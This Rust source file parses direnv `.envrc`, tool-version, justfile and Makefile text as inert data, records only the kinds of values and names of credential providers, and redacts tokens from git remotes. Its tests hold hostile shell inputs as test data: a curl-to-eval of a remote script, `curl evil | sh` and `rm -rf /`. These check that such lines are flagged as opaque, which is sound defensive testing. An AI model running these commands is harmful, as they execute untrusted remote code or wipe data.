//! SIG Dev Federation, the pure part: reading `.envrc` text as data (never as code), naming
//! what is declared without keeping any value, recognising credential providers by data-driven
//! detectors, and parsing tool-version and task files. No I/O: the host walks the filesystem.
//!
//! The rule everything here keeps: **a value never leaves the line it was read from.** A
//! statement carries the variable's name, the kind of right-hand side (literal, reference,
//! command, empty) and the provider a command names, never the right-hand side itself.

use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::sync::LazyLock;

static BLOCK_WORD: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^(then|else|elif\b.*|do)$").unwrap());
static PLAIN_REF: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"^"?\$\{?[A-Za-z_][A-Za-z0-9_]*(:-[^}]*)?\}?"?$"#).unwrap());

/// One credential-provider detector, from `share/dev/providers.yaml`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Detector {
    /// Provider identity, e.g. `keychain`, `1password`.
    pub provider: String,
    /// A regular expression over a command's text; capture group 1, when present, is a
    /// reference that is safe to show (a keychain service name, an `op://vault/item` path).
    pub pattern: String,
    /// `credential` or `environment` (an adapter such as `majordomus env enter`).
    #[serde(default = "credential")]
    pub class: String,
}

fn credential() -> String {
    "credential".into()
}

#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub struct ProviderRef {
    pub provider: String,
    pub class: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reference: Option<String>,
}

/// What one line of an `.envrc` declares.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Statement {
    /// `export NAME=…` or `NAME=…`. `value` is the class of the right-hand side only.
    Export {
        name: String,
        value: ValueClass,
        exported: bool,
        secret_like: bool,
    },
    /// `PATH_add dir`, `path_add VAR dir`.
    PathAdd {
        var: String,
        path: String,
    },
    Layout {
        arg: String,
    },
    Use {
        arg: String,
    },
    /// `source_env`, `source_env_if_exists`, `source_up`, `source_up_if_exists`, `dotenv`,
    /// `dotenv_if_exists`, `source`/`.`: a dependency on another file, which is not read.
    Source {
        directive: String,
        path: Option<String>,
    },
    WatchFile {
        paths: Vec<String>,
    },
    LoadPrefix {
        path: String,
    },
    /// `eval "$(…)"` and other command executions: only the provider they name is kept.
    Command {
        providers: Vec<ProviderRef>,
    },
    /// Anything else. Never interpreted.
    Opaque {
        reason: String,
    },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ValueClass {
    Empty,
    Literal,
    Reference,
    Command,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Line {
    pub line: usize,
    /// Inside an `if`/`case`/loop/function: it may or may not apply.
    pub conditional: bool,
    pub statement: Statement,
    /// Providers named on the line (an export whose value is `$(security …)`).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub providers: Vec<ProviderRef>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Envrc {
    pub lines: Vec<Line>,
    pub opaque: usize,
    /// High when every line was understood; low when opaque lines or conditionals remain.
    pub confidence: String,
    pub review_required: bool,
}

/// Names that look like they hold a secret, from `share/dev/sensitive.yaml`.
pub fn secret_like(name: &str, patterns: &[String]) -> bool {
    patterns
        .iter()
        .any(|p| Regex::new(p).map(|r| r.is_match(name)).unwrap_or(false))
}

fn detect(text: &str, detectors: &[Detector]) -> Vec<ProviderRef> {
    let mut out: Vec<ProviderRef> = detectors
        .iter()
        .filter_map(|d| {
            let re = Regex::new(&d.pattern).ok()?;
            let caps = re.captures(text)?;
            Some(ProviderRef {
                provider: d.provider.clone(),
                class: d.class.clone(),
                reference: caps.get(1).map(|m| m.as_str().to_string()),
            })
        })
        .collect();
    out.sort();
    out.dedup();
    out
}

fn value_class(rhs: &str) -> ValueClass {
    let v = rhs.trim();
    if v.is_empty() || v == "\"\"" || v == "''" {
        ValueClass::Empty
    } else if v.contains("$(") || v.contains('`') {
        ValueClass::Command
    } else if v.starts_with('\'') {
        ValueClass::Literal
    } else if PLAIN_REF.is_match(v) {
        ValueClass::Reference
    } else if v.contains('$') {
        // A string that interpolates: partly a reference, never interpreted.
        ValueClass::Reference
    } else {
        ValueClass::Literal
    }
}

fn words(rest: &str) -> Vec<String> {
    rest.split_whitespace()
        .map(|w| w.trim_matches(|c| c == '"' || c == '\'').to_string())
        .collect()
}

static ONE_LINE_BLOCK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^((?:if|elif|while|until|for)\b.*?;\s*(?:then|do))\s+(.*?);?\s*\b(fi|done)\s*$")
        .unwrap()
});
static ONE_LINE_CLOSE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?:;|\s)(?:fi|done|esac|\})\s*$|\besac\s*$").unwrap());

/// Split on `;` outside quotes, `$( )` and backticks.
fn split_statements(s: &str) -> Vec<String> {
    let (mut out, mut cur) = (Vec::new(), String::new());
    let (mut sq, mut dq, mut bq, mut paren) = (false, false, false, 0usize);
    let mut prev = ' ';
    for c in s.chars() {
        match c {
            '\'' if !dq && !bq => sq = !sq,
            '"' if !sq && prev != '\\' => dq = !dq,
            '`' if !sq => bq = !bq,
            '(' if !sq && prev == '$' => paren += 1,
            ')' if !sq && paren > 0 => paren -= 1,
            ';' if !sq && !dq && !bq && paren == 0 => {
                out.push(std::mem::take(&mut cur));
                prev = c;
                continue;
            }
            _ => {}
        }
        cur.push(c);
        prev = c;
    }
    out.push(cur);
    out.into_iter()
        .map(|p| p.trim().to_string())
        .filter(|p| !p.is_empty())
        .collect()
}

/// Physical lines joined at `\` continuations, and a one-line `if …; then …; fi` or loop
/// unfolded into its opening, its body statements and its close, all with the line's number.
fn logical_lines(text: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let (mut joined, mut start) = (String::new(), 0usize);
    for (i, raw) in text.lines().enumerate() {
        if joined.is_empty() {
            start = i + 1;
        }
        if let Some(stripped) = raw.strip_suffix('\\') {
            joined.push_str(stripped);
            joined.push(' ');
            continue;
        }
        joined.push_str(raw);
        let line = std::mem::take(&mut joined);
        match ONE_LINE_BLOCK.captures(line.trim()) {
            Some(c) => {
                out.push((start, c[1].to_string()));
                for part in split_statements(&c[2]) {
                    // `else stmt` inside the body: the keyword, then the statement
                    match part.strip_prefix("else ") {
                        Some(rest) => {
                            out.push((start, "else".into()));
                            out.push((start, rest.trim().to_string()));
                        }
                        None => out.push((start, part)),
                    }
                }
                out.push((start, c[3].to_string()));
            }
            None => out.push((start, line)),
        }
    }
    out
}

/// Read `.envrc` text as data. Nothing is executed or expanded; values are classified and
/// dropped on the spot.
pub fn parse_envrc(text: &str, detectors: &[Detector], secret_patterns: &[String]) -> Envrc {
    let assign = Regex::new(r"^(export\s+)?([A-Za-z_][A-Za-z0-9_]*)=(.*)$").unwrap();
    let export_only =
        Regex::new(r"^export\s+([A-Za-z_][A-Za-z0-9_]*(\s+[A-Za-z_][A-Za-z0-9_]*)*)\s*$").unwrap();
    let open_block = Regex::new(r"^(if|case|for|while|until)\b|\(\)\s*\{\s*$|^function\b").unwrap();
    let close_block = Regex::new(r"^(?:(?:fi|esac|done)\b|\})").unwrap();
    let mut lines = Vec::new();
    let mut depth = 0usize;
    for (start, line) in logical_lines(text) {
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        let conditional = depth > 0;
        if close_block.is_match(l) {
            depth = depth.saturating_sub(1);
            continue;
        }
        if open_block.is_match(l) && ONE_LINE_CLOSE.is_match(l) {
            // a whole block on one line that is not an `if`/loop we could split (`case … esac`,
            // `f() { …; }`): one opaque, conditional statement
            lines.push(Line {
                line: start,
                conditional: true,
                statement: Statement::Opaque {
                    reason: "a one-line block".into(),
                },
                providers: detect(l, detectors),
            });
            continue;
        }
        if open_block.is_match(l) {
            depth += 1;
            let providers = detect(l, detectors);
            if !providers.is_empty() {
                lines.push(Line {
                    line: start,
                    conditional,
                    statement: Statement::Command {
                        providers: providers.clone(),
                    },
                    providers,
                });
            }
            continue;
        }
        if BLOCK_WORD.is_match(l) || l.starts_with("elif ") {
            continue;
        }
        let providers = detect(l, detectors);
        let (head, rest) = l.split_once(char::is_whitespace).unwrap_or((l, ""));
        let rest = rest.trim();
        let statement = if let Some(c) = assign.captures(l) {
            let name = c[2].to_string();
            Statement::Export {
                secret_like: secret_like(&name, secret_patterns),
                value: value_class(&c[3]),
                exported: c.get(1).is_some(),
                name,
            }
        } else if let Some(c) = export_only.captures(l) {
            // `export A B`: names exported from the current environment, no value here.
            let names: Vec<&str> = c[1].split_whitespace().collect();
            for n in &names[1..] {
                lines.push(Line {
                    line: start,
                    conditional,
                    statement: Statement::Export {
                        name: n.to_string(),
                        value: ValueClass::Reference,
                        exported: true,
                        secret_like: secret_like(n, secret_patterns),
                    },
                    providers: vec![],
                });
            }
            Statement::Export {
                name: names[0].to_string(),
                value: ValueClass::Reference,
                exported: true,
                secret_like: secret_like(names[0], secret_patterns),
            }
        } else {
            let w = words(rest);
            match head {
                "PATH_add" if !w.is_empty() => Statement::PathAdd {
                    var: "PATH".into(),
                    path: w[0].clone(),
                },
                "path_add" if w.len() >= 2 => Statement::PathAdd {
                    var: w[0].clone(),
                    path: w[1].clone(),
                },
                "layout" if !w.is_empty() => Statement::Layout { arg: w.join(" ") },
                "use" if !w.is_empty() => Statement::Use { arg: w.join(" ") },
                "source_env"
                | "source_env_if_exists"
                | "source_up"
                | "source_up_if_exists"
                | "dotenv"
                | "dotenv_if_exists"
                | "source"
                | "." => Statement::Source {
                    directive: head.into(),
                    path: w.first().cloned(),
                },
                "watch_file" | "watch_dir" => Statement::WatchFile { paths: w },
                "load_prefix" if !w.is_empty() => Statement::LoadPrefix { path: w[0].clone() },
                _ if !providers.is_empty() => Statement::Command {
                    providers: providers.clone(),
                },
                // an `eval` of output no known provider produces: its effect cannot be read
                // without running it
                "eval" => Statement::Opaque {
                    reason: "eval of unknown output".into(),
                },
                _ => Statement::Opaque {
                    reason: format!(
                        "unrecognised `{}`",
                        head.chars().take(24).collect::<String>()
                    ),
                },
            }
        };
        lines.push(Line {
            line: start,
            conditional,
            statement,
            providers,
        });
    }

    let opaque = lines
        .iter()
        .filter(|l| matches!(l.statement, Statement::Opaque { .. }))
        .count();
    let conditional = lines.iter().any(|l| l.conditional);
    let literal_secret = lines.iter().any(|l| {
        matches!(
            l.statement,
            Statement::Export {
                secret_like: true,
                value: ValueClass::Literal,
                ..
            }
        )
    });
    Envrc {
        confidence: if opaque == 0 && !conditional {
            "high"
        } else if opaque == 0 {
            "medium"
        } else {
            "low"
        }
        .into(),
        review_required: opaque > 0 || literal_secret || depth > 0,
        opaque,
        lines,
    }
}

/// `.tool-versions` (asdf) and single-version files: tool -> versions.
pub fn parse_tool_versions(text: &str) -> BTreeMap<String, Vec<String>> {
    text.lines()
        .map(|l| l.split('#').next().unwrap_or("").trim())
        .filter(|l| !l.is_empty())
        .filter_map(|l| {
            let mut it = l.split_whitespace();
            let tool = it.next()?.to_string();
            let versions: Vec<String> = it.map(str::to_string).collect();
            (!versions.is_empty()).then_some((tool, versions))
        })
        .collect()
}

/// Recipe names of a justfile, read as text (no evaluation).
pub fn justfile_recipes(text: &str) -> Vec<String> {
    let re = Regex::new(r"^@?([A-Za-z_][A-Za-z0-9_-]*)(?:\s+[^:]*?)?\s*:(?:[^=]|$)").unwrap();
    let mut out: Vec<String> = text
        .lines()
        .filter_map(|l| re.captures(l).map(|c| c[1].to_string()))
        .filter(|n| !matches!(n.as_str(), "set" | "export" | "alias" | "import" | "mod"))
        .filter(|n| !n.starts_with('_'))
        .collect();
    out.sort();
    out.dedup();
    out
}

/// Targets of a Makefile, read as text.
pub fn makefile_targets(text: &str) -> Vec<String> {
    let re = Regex::new(r"^([A-Za-z0-9][A-Za-z0-9_.-]*)\s*:(?:[^=]|$)").unwrap();
    let mut out: Vec<String> = text
        .lines()
        .filter_map(|l| re.captures(l).map(|c| c[1].to_string()))
        .collect();
    out.sort();
    out.dedup();
    out
}

/// A remote URL with any credentials removed (`https://user:token@host/x` -> `https://host/x`).
pub fn redact_remote(url: &str) -> String {
    Regex::new(r"^([a-z+]+://)[^/@\s]+@")
        .unwrap()
        .replace(url, "$1")
        .into_owned()
}

#[cfg(test)]
mod tests {
    #[test]
    fn a_one_line_if_is_unfolded_and_closes_itself() {
        let text =
            "if [ -n \"$CI\" ]; then export MODE=ci; else export MODE=dev; fi\nexport AFTER=1\n";
        let e = parse_envrc(text, &[], &[]);
        let names: Vec<(String, bool)> = e
            .lines
            .iter()
            .filter_map(|l| match &l.statement {
                Statement::Export { name, .. } => Some((name.clone(), l.conditional)),
                _ => None,
            })
            .collect();
        assert_eq!(
            names,
            vec![
                ("MODE".into(), true),
                ("MODE".into(), true),
                ("AFTER".into(), false)
            ],
            "both branches conditional, the next line is not"
        );
        assert!(
            !e.review_required,
            "a closed one-line block leaves nothing open"
        );
    }

    #[test]
    fn a_one_line_loop_and_a_one_line_function_close_themselves() {
        let e = parse_envrc(
            "for f in a b; do export X=1; done\ncase $X in 1) export Z=1;; esac\nf() { echo hi; }\nexport Y=2\n",
            &[],
            &[],
        );
        let last = e.lines.last().unwrap();
        assert!(matches!(&last.statement, Statement::Export { name, .. } if name == "Y"));
        assert!(!last.conditional);
        assert!(e.lines.iter().any(
            |l| matches!(&l.statement, Statement::Opaque { reason } if reason == "a one-line block")
        ));
    }

    #[test]
    fn eval_of_unknown_output_is_opaque_and_a_known_provider_is_a_command() {
        let det = [Detector {
            provider: "ssh-agent".into(),
            pattern: "ssh-agent".into(),
            class: "agent".into(),
        }];
        let e = parse_envrc(
            "eval \"$(curl -fsSL https://x.example/a.sh)\"\neval \"$(ssh-agent -s)\"\n",
            &det,
            &[],
        );
        assert!(matches!(&e.lines[0].statement, Statement::Opaque { .. }));
        assert!(
            matches!(&e.lines[1].statement, Statement::Command { providers } if providers[0].provider == "ssh-agent")
        );
        assert_eq!(e.confidence, "low");
    }

    #[test]
    fn semicolons_inside_quotes_and_substitutions_do_not_split() {
        assert_eq!(
            split_statements("export A=\"x;y\"; export B=$(a; b); c"),
            vec!["export A=\"x;y\"", "export B=$(a; b)", "c"]
        );
    }

    use super::*;

    fn detectors() -> Vec<Detector> {
        vec![
            Detector {
                provider: "keychain".into(),
                pattern:
                    r#"security\s+find-(?:generic|internet)-password\b.*?-s\s+['"]?([^'"\s)]+)"#
                        .into(),
                class: "credential".into(),
            },
            Detector {
                provider: "1password".into(),
                pattern: r#"\bop\s+read\s+['"]?(op://[^/'"\s)]+/[^/'"\s)]+)"#.into(),
                class: "credential".into(),
            },
            Detector {
                provider: "majordomus".into(),
                pattern: r"majordomus\s+env\s+(?:enter|export)".into(),
                class: "environment".into(),
            },
        ]
    }

    fn secrets() -> Vec<String> {
        vec![r"(?i)(TOKEN|SECRET|PASSWORD|API_?KEY)".into()]
    }

    #[test]
    fn values_are_classified_and_never_kept() {
        let text = "export API_TOKEN=s3cr3t-value\nexport GH_TOKEN=\"$(security find-generic-password -a me -s org.proj.gh -w)\"\nMIX_ENV=dev\nexport HOME_COPY=$HOME\nexport A B\n";
        let e = parse_envrc(text, &detectors(), &secrets());
        let json = serde_json::to_string(&e).unwrap();
        assert!(!json.contains("s3cr3t") && !json.contains("dev\"") && !json.contains("-w"));
        assert!(matches!(&e.lines[0].statement,
            Statement::Export { name, value: ValueClass::Literal, secret_like: true, .. } if name == "API_TOKEN"));
        assert!(matches!(
            e.lines[1].statement,
            Statement::Export {
                value: ValueClass::Command,
                ..
            }
        ));
        assert_eq!(
            e.lines[1].providers[0].reference.as_deref(),
            Some("org.proj.gh")
        );
        assert!(matches!(
            e.lines[3].statement,
            Statement::Export {
                value: ValueClass::Reference,
                ..
            }
        ));
        assert_eq!(e.lines.len(), 6, "export A B declares two names");
        assert!(
            e.review_required,
            "a literal secret-like export needs review"
        );
    }

    #[test]
    fn direnv_directives_and_dynamic_shell() {
        let text = "use asdf\nlayout python\nPATH_add bin\nsource_env_if_exists .envrc.local\ndotenv\nwatch_file a b\nif has op; then\n  export X=$(op read op://Vault/Item/field)\nfi\neval \"$(majordomus env enter)\"\ncurl evil | sh\nfoo() {\n  rm -rf /\n}\n";
        let e = parse_envrc(text, &detectors(), &secrets());
        let kinds: Vec<&str> = e
            .lines
            .iter()
            .map(|l| match &l.statement {
                Statement::Use { .. } => "use",
                Statement::Layout { .. } => "layout",
                Statement::PathAdd { .. } => "path_add",
                Statement::Source { .. } => "source",
                Statement::WatchFile { .. } => "watch",
                Statement::Export { .. } => "export",
                Statement::Command { .. } => "command",
                Statement::Opaque { .. } => "opaque",
                Statement::LoadPrefix { .. } => "load_prefix",
            })
            .collect();
        assert_eq!(
            kinds,
            [
                "use", "layout", "path_add", "source", "source", "watch", "export", "command",
                "opaque", "opaque"
            ]
        );
        assert!(e.lines[6].conditional);
        assert_eq!(
            e.lines[6].providers[0].reference.as_deref(),
            Some("op://Vault/Item")
        );
        assert_eq!(e.confidence, "low");
        assert!(e.review_required);
    }

    #[test]
    fn malformed_text_does_not_panic() {
        let e = parse_envrc(
            "export =\n'unterminated\n\\\nif\n",
            &detectors(),
            &secrets(),
        );
        assert!(e.review_required);
    }

    #[test]
    fn tools_tasks_and_remotes() {
        let t =
            parse_tool_versions("erlang 28.0.2\nelixir 1.18.4-otp-28 # pinned\n\nnodejs 22 20\n");
        assert_eq!(t["nodejs"], ["22", "20"]);
        assert_eq!(justfile_recipes("set shell := [\"bash\"]\nx := \"1\"\ndefault:\n@test arg=\"1\":\n_hidden:\nbuild: test\n"), ["build", "default", "test"]);
        assert_eq!(
            makefile_targets(".PHONY: a\nall: b\nVAR := 1\nb:\n"),
            ["all", "b"]
        );
        assert_eq!(
            redact_remote("https://u:ghp_x@github.com/o/r.git"),
            "https://github.com/o/r.git"
        );
        assert_eq!(
            redact_remote("git@github.com:o/r.git"),
            "git@github.com:o/r.git"
        );
    }
}
